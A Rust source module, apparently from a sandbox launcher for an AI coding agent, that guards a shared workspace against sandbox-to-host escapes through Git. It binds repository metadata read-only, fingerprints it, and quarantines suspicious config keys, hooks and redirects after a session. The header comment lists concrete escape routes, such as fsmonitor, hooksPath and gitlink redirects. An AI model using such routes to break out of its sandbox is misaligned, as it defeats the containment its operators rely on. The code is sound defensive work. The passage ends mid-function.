//! Host-side protection of the read-write workspace against sandbox → host escapes through Git.
//!
//! The workspace is shared read-write, so anything the sandbox writes there is later consumed by
//! host tools. Git is the sharpest edge: a repository's `config` (`core.fsmonitor`,
//! `core.hooksPath`, `core.pager`, filter / diff drivers, `!` aliases, includes, …), its `hooks`
//! (`post-index-change` runs on a plain `git status`), a gitlink file (`.git` containing
//! `gitdir: …`), or a `commondir` / `config.worktree` redirect all make the host's next Git
//! command — often run automatically by a shell prompt or an IDE — execute sandbox-chosen
//! commands. That holds for every repository Git reaches from the workspace: the top-level one,
//! its submodules (`.git/modules/**`, entered by a plain `git status` through gitlinks in the
//! index) and linked worktrees (`.git/worktrees/*`), and any nested or embedded repository.
//!
//! Protecting individual files with read-only binds is not enough on its own: the sandbox can
//! rename a parent directory away and recreate the path. The guard works in two steps.
//!
//! 1. **Before launch** ([`prepare`] / [`inspect`]) it walks the workspace without following
//!    symlinks and records every Git location (Git directories, gitlink files, embedded bare
//!    repositories) with content fingerprints. Everything inside the top-level `.git` — the
//!    repository itself, submodule Git directories and worktree admin directories, plus every
//!    directory between them — becomes a mount point (mount points can be neither renamed nor
//!    removed) with `config`, `hooks`, existing redirect files and config includes inside the
//!    workspace read-only on top. [`prepare`] first creates a missing `hooks` directory / `config`
//!    file so they can be protected. Symlinked Git metadata refuses the launch, since binding it
//!    would expose whatever host path it points to.
//! 2. **After the sandbox exits** ([`WorkspaceGuard::audit_after_session`]) it rescans the
//!    workspace and the top-level index (whose gitlinks `git status` recurses into) for Git
//!    metadata the sandbox created or changed. Anything that could run a command — a config key
//!    outside a small allowlist, any include, a hook that is not a `*.sample`, a `commondir` or
//!    gitlink pointing anywhere but a clean or protected Git directory, a new hook in a
//!    `core.hooksPath` directory inside the workspace — is renamed to
//!    `*.sandbox-quarantine-<time>` before control returns to the host shell. Pending `exec`
//!    lines in a rebase / sequencer todo list are reported.
//!
//! Limits: new metadata is handled by the audit, so host tools that run Git in the workspace
//! *while* a session is running (IDE integrations, prompts in other terminals) can reach it
//! first; and the walk stops after [`WALK_ENTRY_BUDGET`] entries and cannot list unreadable
//! directories, which the audit reports.

use anyhow::{Result, bail};
use std::collections::{BTreeMap, BTreeSet, VecDeque};
use std::ffi::{OsStr, OsString};
use std::fs;
use std::hash::{BuildHasher, RandomState};
use std::io::Read;
use std::os::unix::ffi::OsStrExt;
use std::os::unix::fs::{OpenOptionsExt, PermissionsExt};
use std::path::{Component, Path, PathBuf};

/// Directory entries the workspace walk visits before giving up (the audit reports it).
pub const WALK_ENTRY_BUDGET: usize = 1_000_000;
const MAX_MODULE_DEPTH: usize = 8;
const MAX_INCLUDE_DEPTH: usize = 4;
const MAX_SMALL_FILE: u64 = 1 << 20;
const MAX_LINK_FILE: u64 = 16 << 10;
const MAX_INDEX_BYTES: u64 = 1 << 30;
const QUARANTINE_TAG: &str = "sandbox-quarantine";

/// Pending todo lists (relative to the top-level `.git`) whose `exec` lines run on `--continue`.
const TODO_FILES: &[&str] = &["rebase-merge/git-rebase-todo", "sequencer/todo"];

/// Hook names Git runs (`githooks(5)`); only these matter in a `core.hooksPath` directory.
const HOOK_NAMES: &[&str] = &[
    "applypatch-msg",
    "pre-applypatch",
    "post-applypatch",
    "pre-commit",
    "pre-merge-commit",
    "prepare-commit-msg",
    "commit-msg",
    "post-commit",
    "pre-rebase",
    "post-checkout",
    "post-merge",
    "pre-push",
    "pre-receive",
    "update",
    "proc-receive",
    "post-receive",
    "post-update",
    "reference-transaction",
    "push-to-checkout",
    "pre-auto-gc",
    "post-rewrite",
    "sendemail-validate",
    "fsmonitor-watchman",
    "p4-changelist",
    "p4-prepare-changelist",
    "p4-post-changelist",
    "p4-pre-submit",
    "post-index-change",
];

/// What the workspace's top-level `.git` looked like before launch.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum GitState {
    Absent,
    /// Gitlink file (`gitdir: …`) of a linked worktree or submodule checkout.
    GitlinkFile,
    Directory,
}

/// One bind the backend must add, relative to the workspace root. `read_only: false` binds a
/// directory onto itself, which only turns it into a mount point.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct GuardBind {
    pub rel: PathBuf,
    pub read_only: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Kind {
    /// A repository's Git directory: `.git`, a submodule's `modules/<name>`, or an embedded
    /// (bare) repository.
    Repo,
    /// A linked worktree's admin directory (`<gitdir>/worktrees/<name>`).
    WorktreeAdmin,
    /// A `.git` gitlink file.
    Gitlink,
    /// A `.git` symlink.
    Symlink,
}

/// Fingerprints of the parts of a Git location that decide what Git executes (`None`: absent).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
struct Parts {
    config: Option<u64>,
    config_worktree: Option<u64>,
    commondir: Option<u64>,
    hooks: Option<u64>,
    /// Gitlink file content or symlink target.
    link: Option<u64>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct Snap {
    kind: Kind,
    parts: Parts,
}

#[derive(Debug, Clone)]
pub struct WorkspaceGuard {
    pub workspace: PathBuf,
    pub git: GitState,
    /// Binds in mount order (parent mount points first).
    pub binds: Vec<GuardBind>,
    /// Why the pre-launch walk could not cover the whole workspace.
    pub incomplete: Vec<String>,
    /// Every Git location found before launch, workspace-relative.
    snapshot: BTreeMap<PathBuf, Snap>,
    /// Git directories protected by mounts during the session, workspace-relative.
    protected: BTreeSet<PathBuf>,
    /// `core.hooksPath` directories inside the workspace and the hooks they held before launch.
    hooks_paths: Vec<(PathBuf, BTreeMap<OsString, u64>)>,
    /// Existing config include targets inside the workspace and their pre-launch fingerprints.
    existing_includes: Vec<(PathBuf, Option<u64>)>,
    /// Config include targets inside the workspace that did not exist before launch.
    missing_includes: Vec<PathBuf>,
    /// Pending todo lists of the top-level repository before launch.
    todos: BTreeMap<PathBuf, Option<u64>>,
    hasher: RandomState,
}

/// Inspects the workspace and plans the protective binds without changing anything on disk.
/// Fails when Git metadata that would be bound is a symlink.
pub fn inspect(workspace: &Path) -> Result<WorkspaceGuard> {
    inspect_with(workspace, false)
}

/// Like [`inspect`], but first creates a missing `hooks` directory / `config` file in the
/// top-level repository and its submodules so they can be bound read-only. Used right before a
/// launch.
pub fn prepare(workspace: &Path) -> Result<WorkspaceGuard> {
    inspect_with(workspace, true)
}

fn inspect_with(ws: &Path, create_missing: bool) -> Result<WorkspaceGuard> {
    let dot_git = ws.join(".git");
    let git = match fs::symlink_metadata(&dot_git) {
        Err(_) => GitState::Absent,
        Ok(meta) if meta.file_type().is_symlink() => bail!(
            "refusing to start: {} is a symlink. Symlinked Git metadata in the workspace can make \
             the sandbox launcher expose arbitrary host paths; replace it with a real directory \
             or gitlink file (or set `protect_git_hooks = false` to accept the risk)",
            dot_git.display()
        ),
        Ok(meta) if meta.is_file() => GitState::GitlinkFile,
        Ok(meta) if meta.is_dir() => GitState::Directory,
        Ok(_) => GitState::Absent,
    };

    let (mut found, incomplete) = scan_workspace(ws, WALK_ENTRY_BUDGET);
    expand_all(ws, &mut found, true)?;

    let protected: BTreeSet<PathBuf> = found
        .iter()
        .filter(|(rel, kind)| {
            matches!(kind, Kind::Repo | Kind::WorktreeAdmin)
                && (rel.starts_with(".git") || (rel.as_os_str().is_empty() && **kind == Kind::Repo))
        })
        .map(|(rel, _)| rel.clone())
        .collect();

    if create_missing {
        for rel in protected.iter().filter(|r| found[*r] == Kind::Repo) {
            create_missing_metadata(&ws.join(rel));
        }
    }

    let mut binds: BTreeMap<PathBuf, bool> = BTreeMap::new();
    if git == GitState::GitlinkFile {
        binds.insert(PathBuf::from(".git"), true);
    }
    for rel in &protected {
        // Every directory from `.git` down to this Git directory becomes a mount point, so none
        // of them can be renamed away and recreated.
        let mut ancestor = PathBuf::new();
        for comp in rel.components() {
            ancestor.push(comp);
            binds.entry(ancestor.clone()).or_insert(false);
        }
        let names: &[&str] = match found[rel] {
            Kind::Repo => &["config", "hooks", "commondir", "config.worktree"],
            _ => &["commondir", "config.worktree"],
        };
        for name in names {
            let p = ws.join(rel).join(name);
            match fs::symlink_metadata(&p) {
                Err(_) => {}
                Ok(m) if m.file_type().is_symlink() => bail!(
                    "refusing to start: {} is a symlink (possible sandbox escape planted by an \
                     earlier session); inspect and replace it with a regular file/directory",
                    p.display()
                ),
                Ok(_) => {
                    binds.insert(rel.join(name), true);
                }
            }
        }
    }

    let hasher = RandomState::new();
    let mut existing_includes = Vec::new();
    let mut missing_includes = Vec::new();
    let mut hooks_paths = Vec::new();
    if git != GitState::Absent || protected.contains(Path::new("")) {
        let refs = top_config_references(ws, &git, &protected)?;
        for rel in refs.existing_includes {
            // Turn every ancestor directory inside the workspace into a mount point so the sandbox
            // cannot rename a parent directory (e.g. `ci/`) aside and swap in a rogue included config.
            if let Some(parent) = rel.parent() {
                let mut ancestor = PathBuf::new();
                for comp in parent.components() {
                    ancestor.push(comp);
                    binds.entry(ancestor.clone()).or_insert(false);
                }
            }
            binds.insert(rel.clone(), true);
            let fp = fingerprint(&hasher, &ws.join(&rel));
            existing_includes.push((rel, fp));
        }
        missing_includes = refs.missing_includes;
        for rel in refs.hooks_paths {
            let hooks = hook_files(&hasher, &ws.join(&rel));
            hooks_paths.push((rel, hooks));
        }
    }

    let snapshot = found
        .iter()
        .map(|(rel, kind)| (rel.clone(), snap_of(&hasher, ws, rel, *kind)))
        .collect();
    let todos = TODO_FILES
        .iter()
        .map(|f| {
            let rel = Path::new(".git").join(f);
            let fp = fingerprint(&hasher, &ws.join(&rel));
            (rel, fp)
        })
        .collect();

    Ok(WorkspaceGuard {
        workspace: ws.to_path_buf(),
        git,
        binds: binds
            .into_iter()
            .map(|(rel, read_only)| GuardBind { rel, read_only })
            .collect(),
        incomplete,
        snapshot,
        protected,
        hooks_paths,
        existing_includes,
        missing_includes,
        todos,
        hasher,
    })
}

/// Creates `hooks/` and an empty `config` in a Git directory that lacks them. Failures only leave
/// that part unprotected (the audit still checks it), so they are reported, not fatal.
fn create_missing_metadata(gitdir: &Path) {
    let hooks = gitdir.join("hooks");
    if fs::symlink_metadata(&hooks).is_err() {
        if let Err(e) = fs::create_dir(&hooks) {
            eprintln!(
                "[sandbox-claude] warning: could not create {} ({e}); hooks the sandbox adds \
                 there are only caught by the post-session audit",
                shown(&hooks)
            );
        }
    }
    let config = gitdir.join("config");
    if fs::symlink_metadata(&config).is_err() {
        let created = fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .mode(0o644)
            .open(&config);
        if let Err(e) = created {
            eprintln!(
                "[sandbox-claude] warning: could not create {} ({e}); a config the sandbox writes \
                 there is only caught by the post-session audit",
                shown(&config)
            );
        }
    }
}

// ----------------------------------------------------------------------------------------------
// Workspace walk
// ----------------------------------------------------------------------------------------------

/// Breadth-first walk (shallow locations first) that never follows symlinks. Records `.git`
/// entries and embedded Git directories without descending into them.
fn scan_workspace(ws: &Path, budget: usize) -> (BTreeMap<PathBuf, Kind>, Vec<String>) {
    let mut found = BTreeMap::new();
    let mut incomplete = Vec::new();
    let mut queue: VecDeque<PathBuf> = VecDeque::from([PathBuf::new()]);
    let mut seen = 0usize;
    while let Some(rel) = queue.pop_front() {
        let dir = ws.join(&rel);
        let entries = match fs::read_dir(&dir) {
            Ok(e) => e,
            Err(e) => {
                incomplete.push(format!("cannot list {}: {e}", shown(&dir)));
                continue;
            }
        };
        let mut subdirs = Vec::new();
        let (mut head, mut objects, mut refs, mut commondir) = (false, false, false, false);
        for entry in entries {
            let Ok(entry) = entry else {
                incomplete.push(format!("cannot list {}", shown(&dir)));
                break;
            };
            seen += 1;
            if seen > budget {
                incomplete.push(format!("stopped after {budget} directory entries"));
                return (found, incomplete);
            }
            let Ok(ft) = entry.file_type() else { continue };
            let name = entry.file_name();
            match name.as_bytes() {
                b".git" => {
                    let kind = if ft.is_symlink() {
                        Kind::Symlink
                    } else if ft.is_dir() {
                        Kind::Repo
                    } else if ft.is_file() {
                        Kind::Gitlink
                    } else {
                        continue;
                    };
                    found.insert(rel.join(".git"), kind);
                    continue;
                }
                b"HEAD" => head = !ft.is_dir(),
                b"objects" => objects = ft.is_dir() || ft.is_symlink(),
                b"refs" => refs = ft.is_dir() || ft.is_symlink(),
                b"commondir" => commondir = ft.is_file() || ft.is_symlink(),
                _ => {}
            }
            if ft.is_dir() {
                subdirs.push(rel.join(&name));
            }
        }
        if head && (commondir || (objects && refs)) {
            // An embedded (or root bare) Git directory: Git uses it as-is when run inside it.
            let is_root = rel.as_os_str().is_empty();
            found.insert(rel, Kind::Repo);
            if !is_root {
                continue;
            }
        }
        queue.extend(subdirs);
    }
    (found, incomplete)
}

/// Adds submodule and worktree Git directories stored inside every found Git directory. Inside
/// the top-level `.git` (`strict_top`) a symlink there refuses the launch; elsewhere it is skipped.
fn expand_all(ws: &Path, found: &mut BTreeMap<PathBuf, Kind>, strict_top: bool) -> Result<()> {
    let repos: Vec<PathBuf> = found
        .iter()
        .filter(|(_, k)| **k == Kind::Repo)
        .map(|(p, _)| p.clone())
        .collect();
    for rel in repos {
        let strict = strict_top && rel == Path::new(".git");
        expand_gitdir(ws, &rel, strict, 0, found)?;
    }
    Ok(())
}

fn expand_gitdir(
    ws: &Path,
    gitdir: &Path,
    strict: bool,
    depth: usize,
    found: &mut BTreeMap<PathBuf, Kind>,
) -> Result<()> {
    if depth > MAX_MODULE_DEPTH {
        return Ok(());
    }
    let worktrees = gitdir.join("worktrees");
    if real_dir(ws, &worktrees, strict)? {
        for (name, ft) in list_dir(&ws.join(&worktrees)) {
            if ft.is_dir() {
                found.insert(worktrees.join(name), Kind::WorktreeAdmin);
            } else if ft.is_symlink() && strict {
                refuse_symlink(&ws.join(&worktrees).join(name))?;
            }
        }
    }
    expand_modules(ws, &gitdir.join("modules"), strict, depth, found)
}

fn expand_modules(
    ws: &Path,
    dir: &Path,
    strict: bool,
    depth: usize,
    found: &mut BTreeMap<PathBuf, Kind>,
) -> Result<()> {
    if depth > MAX_MODULE_DEPTH || !real_dir(ws, dir, strict)? {
        return Ok(());
    }
    for (name, ft) in list_dir(&ws.join(dir)) {
        let rel = dir.join(&name);
        if ft.is_symlink() {
            if strict {
                refuse_symlink(&ws.join(&rel))?;
            }
            continue;
        }
        if !ft.is_dir() {
            continue;
        }
        if looks_like_gitdir(&ws.join(&rel)) {
            found.insert(rel.clone(), Kind::Repo);
            expand_gitdir(ws, &rel, strict, depth + 1, found)?;
        } else {
            // Submodule names may contain `/`: `modules/a/b` is the Git directory of `a/b`.
            expand_modules(ws, &rel, strict, depth + 1, found)?;
        }
    }
    Ok(())
}

fn refuse_symlink(p: &Path) -> Result<()> {
    bail!(
        "refusing to start: {} is a symlink inside the workspace's Git directory (possible \
         sandbox escape planted by an earlier session); inspect and replace it with a real \
         directory",
        p.display()
    )
}

/// True when `rel` is a real directory; a symlink refuses the launch in strict mode.
fn real_dir(ws: &Path, rel: &Path, strict: bool) -> Result<bool> {
    match fs::symlink_metadata(ws.join(rel)) {
        Ok(m) if m.file_type().is_symlink() => {
            if strict {
                refuse_symlink(&ws.join(rel))?;
            }
            Ok(false)
        }
        Ok(m) => Ok(m.is_dir()),
        Err(_) => Ok(false),
    }
}

fn list_dir(dir: &Path) -> Vec<(OsString, fs::FileType)> {
    let Ok(rd) = fs::read_dir(dir) else {
        return Vec::new();
    };
    rd.filter_map(|e| e.ok())
        .filter_map(|e| Some((e.file_name(), e.file_type().ok()?)))
        .collect()
}

/// Git's own test (`is_git_directory`): `HEAD`, plus `commondir` or `objects/` and `refs/`.
/// Treats symlinks as matching markers (matching Git's `stat()` behavior) without following them.
fn looks_like_gitdir(dir: &Path) -> bool {
    let meta = |n: &str| fs::symlink_metadata(dir.join(n)).ok();
    let is_dir_or_link = |n: &str| meta(n).is_some_and(|m| m.is_dir() || m.file_type().is_symlink());
    let is_file_or_link =
        |n: &str| meta(n).is_some_and(|m| m.is_file() || m.file_type().is_symlink());
    meta("HEAD").is_some_and(|m| !m.is_dir())
        && (is_file_or_link("commondir") || (is_dir_or_link("objects") && is_dir_or_link("refs")))
}

// ----------------------------------------------------------------------------------------------
// Fingerprints
// ----------------------------------------------------------------------------------------------

/// Reads a regular file without following symlinks or blocking on special files.
fn read_regular(path: &Path, limit: u64) -> Result<Vec<u8>, String> {
    let meta = fs::symlink_metadata(path).map_err(|e| e.to_string())?;
    if !meta.file_type().is_file() {
        return Err("not a regular file".into());
    }
    let file = fs::OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK)
        .open(path)
        .map_err(|e| e.to_string())?;
    let mut buf = Vec::new();
    file.take(limit + 1)
        .read_to_end(&mut buf)
        .map_err(|e| e.to_string())?;
    if buf.len() as u64 > limit {
        return Err("too large".into());
    }
    Ok(buf)
}

/// Content fingerprint of a path (`None` when absent). Directories hash their entries one level
/// deep, which covers a hooks directory.
fn fingerprint(h: &RandomState, path: &Path) -> Option<u64> {
    fingerprint_at(h, path, 1)
}

fn fingerprint_at(h: &RandomState, path: &Path, dir_depth: usize) -> Option<u64> {
    let meta = fs::symlink_metadata(path).ok()?;
    let ft = meta.file_type();
    Some(if ft.is_symlink() {
        h.hash_one((b'l', fs::read_link(path).ok()))
    } else if ft.is_file() {
        h.hash_one((b'f', meta.len(), read_regular(path, MAX_SMALL_FILE).ok()))
    } else if ft.is_dir() && dir_depth > 0 {
        let mut items: Vec<(OsString, Option<u64>)> = fs::read_dir(path)
            .map(|rd| {
                rd.filter_map(|e| e.ok())
                    .map(|e| (e.file_name(), fingerprint_at(h, &e.path(), dir_depth - 1)))
                    .collect()
            })
            .unwrap_or_default();
        items.sort();
        h.hash_one((b'd', items))
    } else if ft.is_dir() {
        h.hash_one((b'D', meta.permissions().mode()))
    } else {
        h.hash_one(b'o')
    })
}

fn snap_of(h: &RandomState, ws: &Path, rel: &Path, kind: Kind) -> Snap {
    let abs = ws.join(rel);
    let part = |name: &str| fingerprint(h, &abs.join(name));
    let parts = match kind {
        Kind::Repo => Parts {
            config: part("config"),
            config_worktree: part("config.worktree"),
            commondir: part("commondir"),
            hooks: part("hooks"),
            link: None,
        },
        Kind::WorktreeAdmin => Parts {
            config_worktree: part("config.worktree"),
            commondir: part("commondir"),
            ..Parts::default()
        },
        Kind::Gitlink | Kind::Symlink => Parts {
            link: fingerprint(h, &abs),
            ..Parts::default()
        },
    };
    Snap { kind, parts }
}

/// Fingerprints of the files in a hooks directory that Git would run.
fn hook_files(h: &RandomState, dir: &Path) -> BTreeMap<OsString, u64> {
    if !fs::symlink_metadata(dir).is_ok_and(|m| m.is_dir()) {
        return BTreeMap::new();
    }
    list_dir(dir)
        .into_iter()
        .filter(|(name, _)| HOOK_NAMES.iter().any(|h| name.as_os_str() == OsStr::new(h)))
        .filter_map(|(name, _)| {
            let fp = fingerprint(h, &dir.join(&name))?;
            Some((name, fp))
        })
        .collect()
}

// ----------------------------------------------------------------------------------------------
// Path resolution
// ----------------------------------------------------------------------------------------------

#[derive(Debug, PartialEq, Eq)]
enum Resolved {
    Outside,
    /// Workspace-relative path (no component is a symlink).
    Inside(PathBuf),
    /// The path runs through this workspace-relative symlink.
    SymlinkInside(PathBuf),
}

/// Resolves `target` (absolute, or relative to the absolute `base`) component by component the
/// way the kernel would, so `..` after a symlink is handled physically. Symlinks inside the
/// workspace are reported instead of followed.
fn resolve_in_ws(ws: &Path, base: &Path, target: &Path) -> Resolved {
    let mut cur = if target.is_absolute() {
        PathBuf::from("/")
    } else {
        base.to_path_buf()
    };
    for comp in target.components() {
        match comp {
            Component::RootDir => cur = PathBuf::from("/"),
            Component::Prefix(_) => return Resolved::Outside,
            Component::CurDir => {}
            Component::ParentDir => {
                cur.pop();
            }
            Component::Normal(name) => {
                cur.push(name);
                if fs::symlink_metadata(&cur).is_ok_and(|m| m.file_type().is_symlink()) {
                    if let Ok(rel) = cur.strip_prefix(ws) {
                        return Resolved::SymlinkInside(rel.to_path_buf());
                    }
                    match fs::canonicalize(&cur) {
                        Ok(real) => cur = real,
                        Err(_) => return Resolved::Outside,
                    }
                }
            }
        }
    }
    match cur.strip_prefix(ws) {
        Ok(rel) => Resolved::Inside(rel.to_path_buf()),
        Err(_) => Resolved::Outside,
    }
}

/// Resolves a path-valued Git config entry. `~` and `%(prefix)` expand outside the workspace.
fn resolve_config_path(ws: &Path, base: &Path, value: &[u8]) -> Resolved {
    if value.is_empty() || value.starts_with(b"~") || value.starts_with(b"%(prefix)") {
        return Resolved::Outside;
    }
    resolve_in_ws(ws, base, Path::new(OsStr::from_bytes(value)))
}

/// First component of `rel` (itself included) that is a symlink.
fn first_symlink(ws: &Path, rel: &Path) -> Option<PathBuf> {
    let mut cur = PathBuf::new();
    for comp in rel.components() {
        cur.push(comp);
        if fs::symlink_metadata(ws.join(&cur)).is_ok_and(|m| m.file_type().is_symlink()) {
            return Some(cur);
        }
    }
    None
}

/// Strips trailing `\n` / `\r` exactly like Git does for gitlink and `commondir` files.
fn trim_newlines(mut s: &[u8]) -> &[u8] {
    while let [rest @ .., b'\n' | b'\r'] = s {
        s = rest;
    }
    s
}

// ----------------------------------------------------------------------------------------------
// Top-level config references (includes, core.hooksPath)
// ----------------------------------------------------------------------------------------------

#[derive(Debug, Default)]
struct ConfigRefs {
    existing_includes: Vec<PathBuf>,
    missing_includes: Vec<PathBuf>,
    hooks_paths: Vec<PathBuf>,
}

/// Workspace files the top-level repository's configuration makes Git read or run: include
/// targets (they are configuration too) and `core.hooksPath` directories (every value seen in the
/// system, global and repository configuration, since any of them may be the effective one).
fn top_config_references(
    ws: &Path,
    git: &GitState,
    protected: &BTreeSet<PathBuf>,
) -> Result<ConfigRefs> {
    let mut refs = ConfigRefs::default();
    let mut hooks_values: Vec<(PathBuf, Vec<u8>)> = Vec::new();

    let home = std::env::var_os("HOME").map(PathBuf::from);
    let xdg = std::env::var_os("XDG_CONFIG_HOME")
        .map(PathBuf::from)
        .or_else(|| home.as_ref().map(|h| h.join(".config")));
    let mut outer: Vec<PathBuf> = vec![PathBuf::from("/etc/gitconfig")];
    outer.extend(xdg.map(|x| x.join("git/config")));
    outer.extend(home.map(|h| h.join(".gitconfig")));
    outer.extend(std::env::var_os("GIT_CONFIG_GLOBAL").map(PathBuf::from));
    for file in outer {
        if let Ok(data) = read_regular(&file, MAX_SMALL_FILE)
            && let Some(entries) = parse_git_config(&data)
        {
            hooks_values.extend(
                entries
                    .into_iter()
                    .filter(|e| e.is("core", "hookspath"))
                    .filter_map(|e| e.value.map(|v| (ws.to_path_buf(), v))),
            );
        }
    }

    // Seed with `.git/config`, `.git/config.worktree`, linked-worktree gitdir configs, bare root
    // configs, and every protected submodule/worktree config (preserving each submodule's worktree).
    let mut queue: Vec<(PathBuf, PathBuf, usize)> = Vec::new();
    match git {
        GitState::Directory => {
            queue.push((ws.join(".git/config"), ws.to_path_buf(), 0));
            queue.push((ws.join(".git/config.worktree"), ws.to_path_buf(), 0));
        }
        GitState::GitlinkFile => {
            if let Ok(raw) = read_regular(&ws.join(".git"), MAX_SMALL_FILE)
                && let Some(target_bytes) = trim_newlines(&raw).strip_prefix(b"gitdir:")
            {
                let target_trimmed = target_bytes.trim_ascii();
                if !target_trimmed.is_empty() {
                    let target_path = Path::new(OsStr::from_bytes(target_trimmed));
                    let gitdir = if target_path.is_absolute() {
                        target_path.to_path_buf()
                    } else {
                        ws.join(target_path)
                    };
                    if let Ok(canon_gitdir) = fs::canonicalize(&gitdir) {
                        queue.push((canon_gitdir.join("config"), ws.to_path_buf(), 0));
                        queue.push((canon_gitdir.join("config.worktree"), ws.to_path_buf(), 0));
                        if let Ok(cd_raw) = read_regular(&canon_gitdir.join("commondir"), MAX_SMALL_FILE) {
                            let cd_trimmed = trim_newlines(&cd_raw).trim_ascii();
                            if !cd_trimmed.is_empty() {
                                let cd_path = Path::new(OsStr::from_bytes(cd_trimmed));
                                let common = if cd_path.is_absolute() {
                                    cd_path.to_path_buf()
                                } else {
                                    canon_gitdir.join(cd_path)
                                };
                                if let Ok(canon_common) = fs::canonicalize(&common) {
                                    queue.push((canon_common.join("config"), ws.to_path_buf(), 0));
                                }
                            }
                        }
                    }
                }
            }
        }
        GitState::Absent => {}
    }
    if protected.contains(Path::new("")) {
        queue.push((ws.join("config"), ws.to_path_buf(), 0));
        queue.push((ws.join("config.worktree"), ws.to_path_buf(), 0));
    }
    for rel in protected {
        if rel != Path::new(".git") && !rel.as_os_str().is_empty() {
            let sub_gitdir = ws.join(rel);
            let sub_wt = read_regular(&sub_gitdir.join("config"), MAX_SMALL_FILE)
                .ok()
                .and_then(|d| parse_git_config(&d))
                .and_then(|es| {
                    es.into_iter()
                        .rev()
                        .find(|e| e.is("core", "worktree"))
                        .and_then(|e| e.value)
                })
                .map(|v| {
                    let p = Path::new(OsStr::from_bytes(&v));
                    if p.is_absolute() {
                        p.to_path_buf()
                    } else {
                        sub_gitdir.join(p)
                    }
                })
                .and_then(|p| fs::canonicalize(p).ok())
                .unwrap_or_else(|| ws.to_path_buf());
            queue.push((sub_gitdir.join("config"), sub_wt.clone(), 0));
            queue.push((sub_gitdir.join("config.worktree"), sub_wt, 0));
        }
    }
    while let Some((file, worktree_base, depth)) = queue.pop() {
        let Ok(data) = read_regular(&file, MAX_SMALL_FILE) else {
            continue;
        };
        // A config Git cannot parse makes Git refuse to run at all.
        let Some(entries) = parse_git_config(&data) else {
            continue;
        };
        let dir = file.parent().unwrap_or(ws).to_path_buf();
        for entry in entries {
            if entry.is("core", "hookspath") {
                if let Some(v) = entry.value {
                    hooks_values.push((worktree_base.clone(), v));
                }
                continue;
            }
            let is_include = entry.name == "path"
                && ((entry.section == "include" && entry.subsection.is_none())
                    || (entry.section == "includeif" && entry.subsection.is_some()));
            let Some(value) = entry.value.filter(|_| is_include) else {
                continue;
            };
            match resolve_config_path(ws, &dir, &value) {
                Resolved::Outside => {}
                Resolved::SymlinkInside(link) => bail!(
                    "refusing to start: the Git config include `{}` goes through the symlink {} \
                     inside the workspace, which the sandbox could redirect",
                    String::from_utf8_lossy(&value),
                    ws.join(link).display()
                ),
                Resolved::Inside(rel) => match fs::symlink_metadata(ws.join(&rel)) {
                    Err(_) => {
                        if !refs.missing_includes.contains(&rel) {
                            refs.missing_includes.push(rel);
                        }
                    }
                    Ok(m) if m.is_file() => {
                        if depth < MAX_INCLUDE_DEPTH {
                            queue.push((ws.join(&rel), worktree_base.clone(), depth + 1));
                        }
                        if !refs.existing_includes.contains(&rel) {
                            refs.existing_includes.push(rel);
                        }
                    }
                    Ok(_) => {
                        // Non-regular entry (e.g. directory) could be removed and replaced with a
                        // rogue config file during the session; track it for post-session audit.
                        if !refs.missing_includes.contains(&rel) {
                            refs.missing_includes.push(rel);
                        }
                    }
                },
            }
        }
    }

    for (base, value) in hooks_values {
        match resolve_config_path(ws, &base, &value) {
            Resolved::Outside => {}
            Resolved::SymlinkInside(link) => bail!(
                "refusing to start: core.hooksPath `{}` goes through the symlink {} inside the \
                 workspace, which the sandbox could redirect",
                String::from_utf8_lossy(&value),
                ws.join(link).display()
            ),
            Resolved::Inside(rel) => {
                if !refs.hooks_paths.contains(&rel) {
                    refs.hooks_paths.push(rel);
                }
            }
        }
    }
    Ok(refs)
}

// ----------------------------------------------------------------------------------------------
// Git config parsing (mirrors Git's `config.c`)
// ----------------------------------------------------------------------------------------------

#[derive(Debug, Clone, PartialEq, Eq)]
struct ConfigEntry {
    /// Lower-cased section name.
    section: String,
    subsection: Option<Vec<u8>>,
    /// Lower-cased variable name.
    name: String,
    value: Option<Vec<u8>>,
}

impl ConfigEntry {
    fn is(&self, section: &str, name: &str) -> bool {
        self.section == section && self.subsection.is_none() && self.name == name
    }
}

struct ConfigReader<'a> {
    data: &'a [u8],
    pos: usize,
    eof: bool,
}

impl ConfigReader<'_> {
    /// Git's `get_next_char`: CRLF reads as LF, and the end of input reads as LF with `eof` set.
    fn next(&mut self) -> u8 {
        let Some(&c) = self.data.get(self.pos) else {
            self.eof = true;
            return b'\n';
        };
        self.pos += 1;
        if c == b'\r' && self.data.get(self.pos) == Some(&b'\n') {
            self.pos += 1;
            return b'\n';
        }
        c
    }
}

fn is_c_space(c: u8) -> bool {
    matches!(c, b' ' | b'\t' | b'\n' | b'\x0b' | b'\x0c' | b'\r')
}

fn is_key_char(c: u8) -> bool {
    c.is_ascii_alphanumeric() || c == b'-'
}

/// Entries of a Git config file, or `None` wherever Git itself would reject the file.
fn parse_git_config(data: &[u8]) -> Option<Vec<ConfigEntry>> {
    let mut r = ConfigReader {
        data,
        pos: if data.starts_with(b"\xef\xbb\xbf") { 3 } else { 0 },
        eof: false,
    };
    let mut out = Vec::new();
    let mut section: Option<(String, Option<Vec<u8>>)> = None;
    let mut comment = false;
    loop {
        let c = r.next();
        if c == b'\n' {
            if r.eof {
                return Some(out);
            }
            comment = false;
            continue;
        }
        if comment || is_c_space(c) {
            continue;
        }
        if c == b'#' || c == b';' {
            comment = true;
            continue;
        }
        if c == b'[' {
            section = Some(parse_section_header(&mut r)?);
            continue;
        }
        if !c.is_ascii_alphabetic() {
            return None;
        }
        let (sec, sub) = section.clone()?;
        let mut name = String::from(c.to_ascii_lowercase() as char);
        let mut c = r.next();
        while !r.eof && is_key_char(c) {
            name.push(c.to_ascii_lowercase() as char);
            c = r.next();
        }
        while c == b' ' || c == b'\t' {
            c = r.next();
        }
        let value = match c {
            b'\n' => None,
            b'=' => Some(parse_config_value(&mut r)?),
            _ => return None,
        };
        out.push(ConfigEntry {
            section: sec,
            subsection: sub,
            name,
            value,
        });
    }
}

/// `[section]`, `[section "subsection"]` or the deprecated `[section.subsection]`.
fn parse_section_header(r: &mut ConfigReader) -> Option<(String, Option<Vec<u8>>)> {
    let mut name = String::new();
    loop {
        let c = r.next();
        if r.eof {
